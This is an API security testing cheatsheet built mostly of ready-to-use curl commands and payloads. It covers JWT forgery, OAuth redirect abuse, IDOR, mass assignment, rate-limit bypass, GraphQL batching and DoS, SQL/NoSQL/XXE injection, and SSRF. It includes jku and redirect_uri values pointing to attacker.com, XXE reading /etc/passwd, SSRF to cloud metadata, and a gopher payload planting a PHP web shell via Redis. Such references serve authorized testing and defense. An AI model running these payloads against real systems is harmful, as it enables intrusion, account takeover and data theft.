# API Security Testing

> APIs are the backbone of modern applications. The OWASP API Security Top 10 highlights that Broken Object Level Authorization (BOLA/IDOR), authentication flaws, and excessive data exposure are the most critical API vulnerabilities. API pentesting requires understanding REST, GraphQL, SOAP, and gRPC protocols, as well as authentication mechanisms like JWT, OAuth, and API keys. This cheatsheet covers reconnaissance, authentication bypass, authorization testing, injection, and API-specific attack patterns.

## Summary

* [Tools](#tools)
* [API Reconnaissance](#api-reconnaissance)
    * [Endpoint Discovery](#endpoint-discovery)
    * [Documentation Leaks](#documentation-leaks)
    * [API Fingerprinting](#api-fingerprinting)
* [Authentication Attacks](#authentication-attacks)
    * [API Key Attacks](#api-key-attacks)
    * [JWT Attacks](#jwt-attacks)
    * [OAuth Flow Attacks](#oauth-flow-attacks)
    * [Session Token Attacks](#session-token-attacks)
* [BOLA / IDOR](#bola--idor)
* [BFLA (Broken Function Level Authorization)](#bfla-broken-function-level-authorization)
* [Mass Assignment](#mass-assignment)
* [Rate Limiting Bypass](#rate-limiting-bypass)
* [API Versioning Exploitation](#api-versioning-exploitation)
* [GraphQL Attacks](#graphql-attacks)
    * [Introspection](#introspection)
    * [Query Batching](#query-batching)
    * [Nested Query DoS](#nested-query-dos)
    * [GraphQL Injection](#graphql-injection)
    * [Authorization Bypass](#authorization-bypass)
* [REST API Injection](#rest-api-injection)
* [SOAP Injection](#soap-injection)
* [HTTP Parameter Pollution](#http-parameter-pollution)
* [CORS Misconfiguration](#cors-misconfiguration)
* [Server-Side Request Forgery via API](#server-side-request-forgery-via-api)
* [Excessive Data Exposure](#excessive-data-exposure)
* [MITRE ATT&CK Mapping](#mitre-attck-mapping)
* [References](#references)

## Tools

| Tool | Description |
|------|-------------|
| [Burp Suite](https://portswigger.net/burp) | Web/API security testing proxy |
| [Postman](https://www.postman.com/) | API development and testing client |
| [ffuf](https://github.com/ffuf/ffuf) | Fast web fuzzer for endpoint and parameter discovery |
| [Arjun](https://github.com/s0md3v/Arjun) | HTTP parameter discovery |
| [Kiterunner](https://github.com/assetnote/kiterunner) | API endpoint discovery using wordlists and OpenAPI specs |
| [jwt_tool](https://github.com/ticarpi/jwt_tool) | JWT testing and exploitation |
| [GraphQLmap](https://github.com/swisskyrepo/GraphQLmap) | GraphQL exploitation framework |
| [InQL](https://github.com/doyensec/inql) | Burp Suite extension for GraphQL testing |
| [Clairvoyance](https://github.com/nikitastupin/clairvoyance) | GraphQL schema enumeration when introspection is disabled |
| [mitmproxy](https://mitmproxy.org/) | Interactive HTTPS proxy |
| [Wfuzz](https://github.com/xmendez/wfuzz) | Web fuzzer |
| [nuclei](https://github.com/projectdiscovery/nuclei) | Template-based vulnerability scanner |
| [Hoppscotch](https://github.com/hoppscotch/hoppscotch) | Open source API development ecosystem |
| [SoapUI](https://www.soapui.org/) | SOAP and REST API testing |
| [grpcurl](https://github.com/fullstorydev/grpcurl) | gRPC endpoint testing |

## API Reconnaissance

### Endpoint Discovery

```bash
# Directory brute-forcing for API endpoints
ffuf -u https://target.com/api/FUZZ -w /usr/share/seclists/Discovery/Web-Content/api/api-endpoints.txt -mc 200,201,204,301,302,401,403

# Version enumeration
ffuf -u https://target.com/api/vFUZZ/users -w <(seq 1 10) -mc all -fc 404

# Kiterunner - context-aware API discovery
kr scan https://target.com -w /path/to/routes-large.kite -x 10

# Check common API paths
for path in api v1 v2 v3 graphql swagger docs openapi rest rpc grpc; do
    curl -s -o /dev/null -w "%{http_code} $path\n" "https://target.com/$path/"
done

# Wayback Machine for historical API endpoints
waybackurls target.com | grep -E "api|v[0-9]|graphql|rest" | sort -u

# JavaScript file analysis for API endpoints
# Extract from JS files
curl -s https://target.com/main.js | grep -oE '"/(api|v[0-9])[^"]*"' | sort -u

# GAU (GetAllUrls) for passive endpoint discovery
gau target.com | grep -E "api|graphql|v[0-9]" | sort -u
```

### Documentation Leaks

```bash
# Common documentation endpoints
for path in swagger.json swagger/v1/swagger.json api-docs openapi.json openapi.yaml \
    swagger-ui.html docs api/docs api/swagger api/v1/docs api/v2/docs \
    swagger-resources api/swagger-resources v1/swagger.json v2/swagger.json \
    api/api-docs .well-known/openapi.json graphql/schema _catalog; do
    STATUS=$(curl -s -o /dev/null -w "%{http_code}" "https://target.com/$path")
    if [ "$STATUS" != "404" ] && [ "$STATUS" != "000" ]; then
        echo "[$STATUS] https://target.com/$path"
    fi
done

# Download and analyze OpenAPI spec
curl -s https://target.com/swagger.json | jq '.paths | keys[]'

# WADL discovery (older SOAP/REST services)
curl https://target.com/application.wadl

# gRPC reflection
grpcurl -plaintext target.com:50051 list
grpcurl -plaintext target.com:50051 describe SERVICE_NAME
```

### API Fingerprinting

```bash
# Identify API framework from headers
curl -v https://target.com/api/ 2>&1 | grep -iE "server:|x-powered-by:|x-aspnet|x-request-id"

# Error-based fingerprinting
curl https://target.com/api/nonexistent
# Django REST: {"detail": "Not found."}
# Express: {"error": "Not found"} or Cannot GET /api/nonexistent
# Spring: {"timestamp":...,"status":404,"error":"Not Found","path":...}
# ASP.NET: {"Message":"No HTTP resource was found..."}
# Flask: 404 NOT FOUND
# FastAPI: {"detail":"Not Found"}

# Method-based fingerprinting
curl -X OPTIONS https://target.com/api/users -v 2>&1 | grep "Allow:"
curl -X PATCH https://target.com/api/users -v  # 405 reveals supported methods
```

## Authentication Attacks

### API Key Attacks

```bash
# Check if API key is required
curl https://target.com/api/users
curl https://target.com/api/users -H "X-API-Key: test"
curl https://target.com/api/users -H "Authorization: Bearer test"

# Common API key header names
# X-API-Key, Authorization, X-Auth-Token, X-Access-Token, api_key, apikey, token

# API key in query string (often logged/cached)
curl "https://target.com/api/users?api_key=KEY"

# Check if key validation is bypassable
curl https://target.com/api/users -H "X-API-Key: "         # empty
curl https://target.com/api/users -H "X-API-Key: null"      # null
curl https://target.com/api/users -H "X-API-Key: undefined" # undefined
curl https://target.com/api/users -H "X-API-Key: []"        # array
curl https://target.com/api/users -H "X-API-Key: {}"        # object

# Search for leaked API keys
trufflehog git https://github.com/target/repo
gitleaks detect -s /path/to/repo

# Common places keys leak: JavaScript files, mobile app binaries, public GitHub repos
# .env files, docker-compose.yml, CI/CD configs, error messages
```

### JWT Attacks

```bash
# Decode JWT (header.payload.signature)
echo "JWT_TOKEN" | cut -d'.' -f1 | base64 -d 2>/dev/null
echo "JWT_TOKEN" | cut -d'.' -f2 | base64 -d 2>/dev/null

# jwt_tool - comprehensive JWT testing
python3 jwt_tool.py JWT_TOKEN

# Algorithm None attack (remove signature verification)
python3 jwt_tool.py JWT_TOKEN -X a

# RS256 to HS256 confusion (sign with public key as HMAC secret)
python3 jwt_tool.py JWT_TOKEN -X k -pk public.pem

# Brute-force weak signing secret
python3 jwt_tool.py JWT_TOKEN -C -d /usr/share/wordlists/rockyou.txt

# hashcat JWT cracking (mode 16500)
hashcat -m 16500 jwt_hash.txt /usr/share/wordlists/rockyou.txt

# kid (Key ID) injection
# SQL injection via kid
python3 jwt_tool.py JWT_TOKEN -I -hc kid -hv "../../dev/null" -S hs256 -p ""
python3 jwt_tool.py JWT_TOKEN -I -hc kid -hv "' UNION SELECT 'secret' -- " -S hs256 -p "secret"

# jku/x5u header injection (point to attacker-controlled key)
python3 jwt_tool.py JWT_TOKEN -X s -ju "https://attacker.com/jwks.json"

# Modify claims
python3 jwt_tool.py JWT_TOKEN -T -S hs256 -p "secret"
# Then manually edit: change "role":"user" to "role":"admin", "sub":"admin", etc.

# JWT with no expiration
# Check if exp claim is validated
python3 jwt_tool.py JWT_TOKEN -I -pc exp -pv 9999999999 -S hs256 -p "secret"

# Common weak secrets: secret, password, 123456, your-256-bit-secret, changeme
```

### OAuth Flow Attacks

```bash
# 1. Redirect URI manipulation
# Open redirect via path traversal
?redirect_uri=https://legit.com/../attacker.com
# Subdomain takeover
?redirect_uri=https://unused.legit.com  # if subdomain is dangling
# Fragment/parameter injection
?redirect_uri=https://legit.com/callback%23attacker.com
?redirect_uri=https://legit.com/callback?next=https://attacker.com
# @ confusion
?redirect_uri=https://legit.com@attacker.com

# 2. Missing state parameter (CSRF)
# Remove state= from authorization URL
# If no state validation: forge authorization requests

# 3. Authorization code reuse
# Use an intercepted code twice - second use should fail
# If it doesn't, the server doesn't invalidate codes

# 4. PKCE downgrade
# If server supports PKCE but doesn't require it:
# Remove code_challenge from auth request
# Submit token request without code_verifier

# 5. Token leakage via Referer
# After redirect with token in URL, check if Referer leaks it
# Especially with fragment (#access_token=...) in implicit flow

# 6. Scope escalation
?scope=read%20write%20admin
?scope=openid+profile+email+admin

# 7. Client secret brute-force (if client_secret_post)
ffuf -u https://target.com/oauth/token -X POST -d "grant_type=client_credentials&client_id=CLIENT&client_secret=FUZZ" -w /usr/share/seclists/Passwords/Common-Credentials/best1050.txt -fc 401
```

### Session Token Attacks

```bash
# Token in URL (leaks via Referer, logs, browser history)
curl "https://target.com/api/data?token=SESSION_TOKEN"

# Predictable token generation
# Collect multiple tokens and analyze:
# - Sequential patterns
# - Timestamp-based generation
# - Weak randomness (short token, base64 of incrementing number)

# Session fixation via API
# 1. Get a valid session token
# 2. Send it to victim (via URL, cookie injection)
# 3. Victim authenticates, token becomes privileged
# 4. Attacker uses same token

# Token not invalidated on logout
curl -X POST https://target.com/api/logout -H "Authorization: Bearer TOKEN"
# Then try using TOKEN again
curl https://target.com/api/profile -H "Authorization: Bearer TOKEN"
# If 200: token not properly invalidated

# Token not invalidated on password change
# Change password via API, then test old token
```

## BOLA / IDOR

Broken Object Level Authorization — accessing resources belonging to other users by changing identifiers.

```bash
# Numeric ID enumeration
curl https://target.com/api/users/1 -H "Authorization: Bearer USER_TOKEN"
curl https://target.com/api/users/2 -H "Authorization: Bearer USER_TOKEN"

# UUID prediction (check if sequential or v1 time-based)
# v1 UUIDs leak MAC and timestamp
curl https://target.com/api/orders/550e8400-e29b-41d4-a716-446655440000

# IDOR in request body
curl -X PUT https://target.com/api/profile -H "Authorization: Bearer USER_TOKEN" \
  -H "Content-Type: application/json" -d '{"user_id": 2, "email": "attacker@evil.com"}'

# IDOR via parameter pollution
curl "https://target.com/api/orders?user_id=1&user_id=2"

# IDOR in file references
curl https://target.com/api/documents/invoice_001.pdf
curl https://target.com/api/documents/invoice_002.pdf

# IDOR with HTTP method switching
curl https://target.com/api/users/2         # GET might be blocked
curl -X PUT https://target.com/api/users/2  # PUT might not check authorization
curl -X DELETE https://target.com/api/users/2  # DELETE might be unprotected

# IDOR in GraphQL
# query { user(id: "other_user_id") { email, ssn, address } }

# Encoded/hashed IDs
# Try: base64 decode, MD5/SHA1 of sequential numbers, reverse engineering
echo -n "2" | md5sum  # check if ID is md5(sequential_number)
echo "MQ==" | base64 -d  # check if base64 encoded
```

## BFLA (Broken Function Level Authorization)

Accessing administrative or privileged API endpoints with regular user credentials.

```bash
# Try admin endpoints with regular user token
curl https://target.com/api/admin/users -H "Authorization: Bearer USER_TOKEN"
curl https://target.com/api/users -X DELETE -H "Authorization: Bearer USER_TOKEN"

# Method-based BFLA
curl https://target.com/api/users -X GET  # allowed for regular users
curl https://target.com/api/users -X POST -H "Authorization: Bearer USER_TOKEN" \
  -d '{"username":"new","role":"admin"}'   # should be admin-only

# Path-based privilege escalation
curl https://target.com/api/v1/user/settings      # regular endpoint
curl https://target.com/api/v1/admin/settings      # admin endpoint
curl https://target.com/api/internal/users          # internal endpoint

# Common admin endpoint patterns
for path in admin manage internal dashboard config system debug actuator \
    health metrics info env beans; do
    STATUS=$(curl -s -o /dev/null -w "%{http_code}" "https://target.com/api/$path" \
        -H "Authorization: Bearer USER_TOKEN")
    echo "[$STATUS] /api/$path"
done

# HTTP method override
curl https://target.com/api/users -X POST \
  -H "X-HTTP-Method-Override: DELETE" \
  -H "Authorization: Bearer USER_TOKEN"
# Also: X-Method-Override, X-HTTP-Method, _method parameter
```

## Mass Assignment

Modify object properties that should be read-only or restricted by including extra fields in API requests.

```bash
# Registration - add admin role
curl -X POST https://target.com/api/register -H "Content-Type: application/json" \
  -d '{"username":"attacker","password":"pass","role":"admin","isAdmin":true}'

# Profile update - escalate privileges
curl -X PUT https://target.com/api/profile -H "Authorization: Bearer TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"name":"attacker","role":"admin","verified":true,"credits":99999}'

# Common mass assignment fields to try
# role, admin, isAdmin, is_admin, privilege, permissions, verified, active
# balance, credits, price, discount, subscription, plan
# approved, confirmed, email_verified, two_factor_enabled

# Find allowed fields by examining:
# - API documentation
# - Response bodies (all fields returned are candidates)
# - Error messages ("Unknown field: xxx" reveals valid field names)
# - Different API versions (v1 may accept fields v2 filters)

# Dot notation / nested object injection
curl -X PUT https://target.com/api/profile -H "Content-Type: application/json" \
  -d '{"name":"attacker","address.role":"admin"}'
  
# Array injection
curl -X PUT https://target.com/api/profile -H "Content-Type: application/json" \
  -d '{"name":"attacker","roles":["user","admin"]}'
```

## Rate Limiting Bypass

```bash
# IP rotation headers
curl https://target.com/api/login -H "X-Forwarded-For: 1.2.3.4"
curl https://target.com/api/login -H "X-Forwarded-For: 1.2.3.5"
# Other headers: X-Real-IP, X-Originating-IP, X-Client-IP, X-Remote-IP, True-Client-IP

# Case variation
curl https://target.com/api/login
curl https://target.com/Api/Login
curl https://target.com/API/LOGIN

# Path manipulation
curl https://target.com/api/login
curl https://target.com/api/login/
curl https://target.com/api/./login
curl https://target.com/api/login?dummy=1
curl https://target.com/%61%70%69/login  # URL encoding

# HTTP method variation (if rate limit is method-specific)
curl -X GET "https://target.com/api/login?user=admin&pass=FUZZ"
curl -X POST https://target.com/api/login -d "user=admin&pass=FUZZ"

# Add whitespace / null bytes
curl https://target.com/api/login -d "username=admin&password=pass%00"
curl https://target.com/api/login -d "username=admin &password=pass"

# Distribute across API versions
curl https://target.com/api/v1/login -d "user=admin&pass=test1"
curl https://target.com/api/v2/login -d "user=admin&pass=test2"

# Slowloris-style (stay under rate per second by using longer windows)
# Send requests at a rate just under the threshold

# Use different parameter formats
curl -X POST https://target.com/api/login -H "Content-Type: application/json" -d '{"u":"admin","p":"pass"}'
curl -X POST https://target.com/api/login -H "Content-Type: application/xml" -d '<login><u>admin</u><p>pass</p></login>'
```

## API Versioning Exploitation

```bash
# Old API versions may lack security controls
curl https://target.com/api/v1/users   # old, may lack auth
curl https://target.com/api/v2/users   # current, requires auth

# Version header manipulation
curl https://target.com/api/users -H "Accept: application/vnd.api.v1+json"
curl https://target.com/api/users -H "Api-Version: 1"
curl https://target.com/api/users -H "X-Api-Version: 2023-01-01"

# Check deprecated endpoints
curl https://target.com/api/v0/admin
curl https://target.com/api/beta/admin
curl https://target.com/api/internal/admin
curl https://target.com/api/legacy/admin
```

## GraphQL Attacks

### Introspection

```bash
# Full introspection query
curl -X POST https://target.com/graphql -H "Content-Type: application/json" \
  -d '{"query":"{ __schema { types { name fields { name type { name } } } } }"}'

# Shorter introspection
curl -X POST https://target.com/graphql -H "Content-Type: application/json" \
  -d '{"query":"{ __schema { queryType { name } mutationType { name } types { name kind fields { name args { name type { name } } type { name } } } } }"}'

# If introspection is disabled, try:
# 1. Use Clairvoyance for field suggestion brute-force
python3 clairvoyance.py https://target.com/graphql -o schema.json -w wordlist.txt

# 2. Try introspection via GET
curl "https://target.com/graphql?query=%7B__schema%7Btypes%7Bname%7D%7D%7D"

# 3. Introspection with different content types
curl -X POST https://target.com/graphql -H "Content-Type: application/x-www-form-urlencoded" \
  -d 'query={__schema{types{name}}}'

# 4. GraphQL endpoint aliases
# /graphql, /graphiql, /v1/graphql, /api/graphql, /query, /gql
```

### Query Batching

```bash
# Batch queries (bypass rate limiting, brute-force in one request)
curl -X POST https://target.com/graphql -H "Content-Type: application/json" -d '[
  {"query":"mutation { login(user:\"admin\",pass:\"password1\") { token } }"},
  {"query":"mutation { login(user:\"admin\",pass:\"password2\") { token } }"},
  {"query":"mutation { login(user:\"admin\",pass:\"password3\") { token } }"}
]'

# Alias-based batching (if array batching is blocked)
curl -X POST https://target.com/graphql -H "Content-Type: application/json" -d '{
  "query": "{ a1: login(user:\"admin\",pass:\"pass1\") { token } a2: login(user:\"admin\",pass:\"pass2\") { token } a3: login(user:\"admin\",pass:\"pass3\") { token } }"
}'
```

### Nested Query DoS

```bash
# Deep nesting to cause resource exhaustion
# If type User has field friends: [User], recursive queries are possible
curl -X POST https://target.com/graphql -H "Content-Type: application/json" -d '{
  "query": "{ users { friends { friends { friends { friends { friends { name } } } } } } }"
}'

# Circular fragment reference
curl -X POST https://target.com/graphql -H "Content-Type: application/json" -d '{
  "query": "{ ...A } fragment A on Query { users { ...B } } fragment B on User { friends { ...A } }"
}'

# Wide query (request all fields repeatedly)
# Combine with batching for maximum impact
```

### GraphQL Injection

```bash
# SQL injection via GraphQL arguments
curl -X POST https://target.com/graphql -H "Content-Type: application/json" \
  -d '{"query":"{ user(name:\"admin\\\" OR 1=1--\") { id email } }"}'

# NoSQL injection
curl -X POST https://target.com/graphql -H "Content-Type: application/json" \
  -d '{"query":"{ user(filter: {username: {$regex: \".*\"}}) { id email } }"}'

# OS command injection in mutations
curl -X POST https://target.com/graphql -H "Content-Type: application/json" \
  -d '{"query":"mutation { importData(url:\"http://localhost; id\") { result } }"}'
```

### Authorization Bypass

```bash
# Access other users' data via direct object reference
curl -X POST https://target.com/graphql -H "Content-Type: application/json" \
  -H "Authorization: Bearer USER_TOKEN" \
  -d '{"query":"{ user(id: \"other_user_id\") { email ssn creditCard } }"}'

# Access admin-only mutations
curl -X POST https://target.com/graphql -H "Content-Type: application/json" \
  -H "Authorization: Bearer USER_TOKEN" \
  -d '{"query":"mutation { deleteUser(id: \"other_user_id\") { success } }"}'

# Field-level authorization bypass
# Regular query returns limited fields; try requesting sensitive ones
curl -X POST https://target.com/graphql -H "Content-Type: application/json" \
  -H "Authorization: Bearer USER_TOKEN" \
  -d '{"query":"{ me { id email role passwordHash apiKey } }"}'
```

## REST API Injection

```bash
# SQL injection in API parameters
curl "https://target.com/api/users?sort=id%3BSELECT+SLEEP(5)--"
curl -X POST https://target.com/api/search -d '{"query":"test\" OR 1=1--"}'

# NoSQL injection (MongoDB)
curl -X POST https://target.com/api/login -H "Content-Type: application/json" \
  -d '{"username":"admin","password":{"$ne":""}}'
curl -X POST https://target.com/api/login -H "Content-Type: application/json" \
  -d '{"username":"admin","password":{"$gt":""}}'
curl -X POST https://target.com/api/users -H "Content-Type: application/json" \
  -d '{"username":{"$regex":"^a"}}'

# SSRF via API parameters
curl -X POST https://target.com/api/fetch -H "Content-Type: application/json" \
  -d '{"url":"http://169.254.169.254/latest/meta-data/"}'
curl -X POST https://target.com/api/webhook -H "Content-Type: application/json" \
  -d '{"callback_url":"http://internal-service:8080/admin"}'

# XXE via XML API
curl -X POST https://target.com/api/parse -H "Content-Type: application/xml" \
  -d '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root>&xxe;</root>'

# SSTI in API responses (if server renders templates with user input)
curl "https://target.com/api/greet?name={{7*7}}"
curl "https://target.com/api/greet?name=${7*7}"
```

## SOAP Injection

```bash
# SOAP action spoofing
curl -X POST https://target.com/ws -H "Content-Type: text/xml" \
  -H "SOAPAction: \"AdminAction\"" \
  -d '<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/">
  <soapenv:Body><AdminAction><param>value</param></AdminAction></soapenv:Body>
  </soapenv:Envelope>'

# XXE in SOAP
curl -X POST https://target.com/ws -H "Content-Type: text/xml" \
  -d '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
  <soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/">
  <soapenv:Body><GetUser><name>&xxe;</name></GetUser></soapenv:Body>
  </soapenv:Envelope>'

# SQL injection in SOAP parameters
curl -X POST https://target.com/ws -H "Content-Type: text/xml" \
  -d '<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/">
  <soapenv:Body><GetUser><id>1 OR 1=1</id></GetUser></soapenv:Body>
  </soapenv:Envelope>'

# WSDL enumeration
curl https://target.com/ws?wsdl
```

## HTTP Parameter Pollution

```bash
# Server-side: duplicate parameters may be handled differently
curl "https://target.com/api/transfer?to=attacker&amount=100&to=victim"
# PHP/Apache: last value wins (to=victim)
# ASP.NET: concatenates (to=attacker,victim)
# Express/Node: first value wins (to=attacker)

# Bypass authorization via HPP
curl "https://target.com/api/admin?role=user&role=admin"

# Content-type confusion
curl -X POST https://target.com/api/login \
  -H "Content-Type: application/json" \
  -d '{"user":"admin","pass":"test"}'
# vs
curl -X POST https://target.com/api/login \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d 'user=admin&pass=test'
# Different parsers may have different validation
```

## CORS Misconfiguration

```bash
# Check for reflected Origin
curl -v https://target.com/api/users -H "Origin: https://evil.com" 2>&1 | grep -i "access-control"
# Vulnerable if: Access-Control-Allow-Origin: https://evil.com + Access-Control-Allow-Credentials: true

# Null origin
curl -v https://target.com/api/users -H "Origin: null" 2>&1 | grep -i "access-control"

# Subdomain wildcard
curl -v https://target.com/api/users -H "Origin: https://evil.target.com" 2>&1 | grep -i "access-control"

# Regex bypass
curl -v https://target.com/api/users -H "Origin: https://target.com.evil.com" 2>&1 | grep -i "access-control"
curl -v https://target.com/api/users -H "Origin: https://targetncom.evil.com" 2>&1 | grep -i "access-control"

# Wildcard with credentials (misconfigured but browsers block this)
# Access-Control-Allow-Origin: * with Access-Control-Allow-Credentials: true
```

## Server-Side Request Forgery via API

```bash
# URL parameters that fetch resources
curl -X POST https://target.com/api/preview -d '{"url":"http://169.254.169.254/latest/meta-data/"}'
curl -X POST https://target.com/api/import -d '{"url":"file:///etc/passwd"}'
curl -X POST https://target.com/api/webhook -d '{"url":"http://internal:8080/admin"}'

# Bypass filters
# IP notation tricks
http://2130706433/           # decimal for 127.0.0.1
http://0x7f000001/           # hex for 127.0.0.1
http://017700000001/         # octal for 127.0.0.1
http://[::1]/                # IPv6 loopback
http://127.0.0.1.nip.io/    # DNS rebinding

# Protocol smuggling
gopher://127.0.0.1:6379/_SET%20shell%20%22<%3Fphp%20system($_GET['cmd'])%3B%20%3F>%22
dict://127.0.0.1:6379/SET:shell:%22payload%22
```

## Excessive Data Exposure

```bash
# Check if API returns more fields than the UI displays
# Compare browser response with direct API response
curl https://target.com/api/users/me -H "Authorization: Bearer TOKEN" | jq .
# Look for: internal IDs, email, phone, address, role, permissions, tokens, hashes

# Debug/verbose mode parameters
curl "https://target.com/api/users?debug=true"
curl "https://target.com/api/users?verbose=1"
curl "https://target.com/api/users?fields=all"

# Different response formats may expose more data
curl https://target.com/api/users -H "Accept: application/xml"
curl https://target.com/api/users -H "Accept: text/csv"

# Pagination abuse (dump entire dataset)
curl "https://target.com/api/users?page=1&per_page=10000"
curl "https://target.com/api/users?limit=999999&offset=0"
```

## MITRE ATT&CK Mapping

| Technique | ID | Tactic |
|-----------|-----|--------|
| Exploit Public-Facing Application | T1190 | Initial Access |
| Valid Accounts | T1078 | Persistence |
| Brute Force | T1110 | Credential Access |
| Steal Application Access Token | T1528 | Credential Access |
| Exploitation for Privilege Escalation | T1068 | Privilege Escalation |

## References

* [OWASP API Security Top 10 (2023)](https://owasp.org/API-Security/editions/2023/en/0x00-header/)
* [PayloadsAllTheThings - GraphQL Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/GraphQL%20Injection)
* [HackTricks - API Pentesting](https://book.hacktricks.wiki/en/network-services-pentesting/pentesting-web/web-api-pentesting.html)
* [PortSwigger - API Testing](https://portswigger.net/web-security/api-testing)
* [jwt.io - JWT Debugger](https://jwt.io/)
* [ticarpi/jwt_tool Wiki](https://github.com/ticarpi/jwt_tool/wiki)
* [GraphQL Security Checklist](https://graphql.security/)
* [Assetnote - API Hacking](https://blog.assetnote.io/)
